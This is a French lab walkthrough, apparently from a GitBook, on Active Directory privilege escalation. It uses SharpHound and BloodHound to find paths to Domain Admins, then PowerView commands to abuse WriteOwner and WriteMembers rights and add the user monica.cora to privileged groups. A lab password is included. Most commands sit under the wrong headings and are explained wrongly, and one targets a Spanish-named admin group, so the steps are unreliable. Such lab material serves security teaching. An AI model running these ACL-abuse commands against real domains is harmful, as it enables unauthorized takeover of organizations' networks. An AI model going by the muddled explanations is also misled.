---
icon: diagram-project
---

# Analyse avec BloodHound

Après avoir généré les objets vulnérables, on peut relancer une collecte SharpHound :

{% code overflow="wrap" %}
```powershell
 . .\SharpHound.exe
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3252).png" alt=""><figcaption></figcaption></figure>

SharpHound génère un fichier `.zip`.

Ensuite, on lance BloodHound :

{% code overflow="wrap" %}
```powershell
bloodhound --no-sandbox &
```
{% endcode %}

Puis on importe le fichier `.zip` dans BloodHound.

Après l’import, on peut voir :

* les nouveaux utilisateurs ;
* les nouveaux groupes ;
* les nouvelles ACL ;
* les chemins de privilèges ;
* les relations entre objets.

<figure><img src="../../.gitbook/assets/image (3253).png" alt=""><figcaption></figcaption></figure>

### Recherche d’un chemin vers Domain Admin

<figure><img src="../../.gitbook/assets/image (3254).png" alt=""><figcaption></figcaption></figure>

Dans BloodHound, on utilise l’analyse :

{% code overflow="wrap" %}
```bash
Find Shortest Paths to Domain Admins
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3255).png" alt=""><figcaption></figcaption></figure>

Cette requête permet de trouver les chemins les plus courts vers le groupe des administrateurs du domaine.

Dans le lab, BloodHound montre par exemple un groupe :

```bash
IT ADMINS
```

<figure><img src="../../.gitbook/assets/image (3256).png" alt=""><figcaption></figcaption></figure>

Ce groupe contient plusieurs utilisateurs, comme :

```bash
Deidre Corry
Lisette.pru
Gypsy.nelle
```

<figure><img src="../../.gitbook/assets/image (3257).png" alt=""><figcaption></figcaption></figure>

On peut alors analyser les relations entre les groupes, par exemple :

```wasm
Project Management → IT ADMINS → Admins. du domaine
```

L’objectif est de comprendre comment une mauvaise configuration de permissions peut mener vers un groupe privilégié.

<figure><img src="../../.gitbook/assets/image (3259).png" alt=""><figcaption></figcaption></figure>

### Exploitation d’une mauvaise configuration ACL

> Cette étape est réalisée uniquement dans un laboratoire autorisé.

Dans ce scénario, l’utilisateur `monica.cora` possède un chemin exploitable vers le groupe :

```
IT ADMINS
```

On va utiliser ses droits pour prendre le contrôle de ce groupe, puis progresser vers un groupe plus privilégié.

<figure><img src="../../.gitbook/assets/image (3267).png" alt=""><figcaption></figcaption></figure>

### Connexion avec l’utilisateur monica.cora

<figure><img src="../../.gitbook/assets/image (3268).png" alt=""><figcaption></figcaption></figure>

On se connecte avec l’utilisateur :

{% code overflow="wrap" %}
```
monica.cora
```
{% endcode %}

Mot de passe utilisé dans le lab :

```
Password123$
```

On ouvre une session PowerShell avec cet utilisateur :

<pre class="language-powershell" data-overflow="wrap"><code class="lang-powershell">runas /user:whoami\monica.cora /netonly powershell

<strong>. C:\Users\user1\Desktop\PowerView.ps1
</strong></code></pre>

Explication :

* `runas` lance un programme avec un autre utilisateur ;
* `/netonly` utilise ces identifiants uniquement pour les accès réseau ;
* `powershell` ouvre une nouvelle session PowerShell.

### Chargement de PowerView

Dans la nouvelle session PowerShell :

{% code overflow="wrap" %}
```bash
Set-DomainObjectOwner -Identity "IT ADMINS" -OwnerIdentity monica.cora
```
{% endcode %}

Cela charge PowerView dans la session de `monica.cora`.

<figure><img src="../../.gitbook/assets/image (3269).png" alt=""><figcaption></figcaption></figure>

### Exploitation du droit WriteOwner

Le droit **WriteOwner** permet de changer le propriétaire d’un objet Active Directory.

Dans ce scénario, `monica.cora` devient propriétaire du groupe :

```
IT ADMINS
```

<figure><img src="../../.gitbook/assets/image (3270).png" alt=""><figcaption></figcaption></figure>

Commande :

{% code overflow="wrap" %}
```powershell
Add-DomainObjectAcl -TargetIdentity "IT ADMINS" -Rights WriteMembers -PrincipalIdentity monica.cora
```
{% endcode %}

Après cette étape, le propriétaire de l’objet devient :

```
WHOAMI\monica.cora
```

<figure><img src="../../.gitbook/assets/image (3271).png" alt=""><figcaption></figcaption></figure>

### Ajout du droit WriteMembers

Être propriétaire d’un objet permet généralement de modifier sa DACL.

On ajoute donc à `monica.cora` le droit de modifier les membres du groupe `IT ADMINS`.

{% code overflow="wrap" %}
```powershell
Add-DomainGroupMember -Identity 'IT ADMINS' -Members 'monica.cora'
```
{% endcode %}

Ce droit permet à `monica.cora` d’ajouter des membres dans le groupe `IT ADMINS`.

<figure><img src="../../.gitbook/assets/image (3272).png" alt=""><figcaption></figcaption></figure>

### Ajout de monica.cora au groupe IT ADMINS

On ajoute maintenant `monica.cora` dans le groupe :

{% code overflow="wrap" %}
```powershell
Add-DomainGroupMember -Identity 'Admins. del dominio' -Members 'monica.cora'
```
{% endcode %}

Pour vérifier :

```wasm
Get-DomainGroupMember -Identity "IT ADMINS" | select MemberName
```
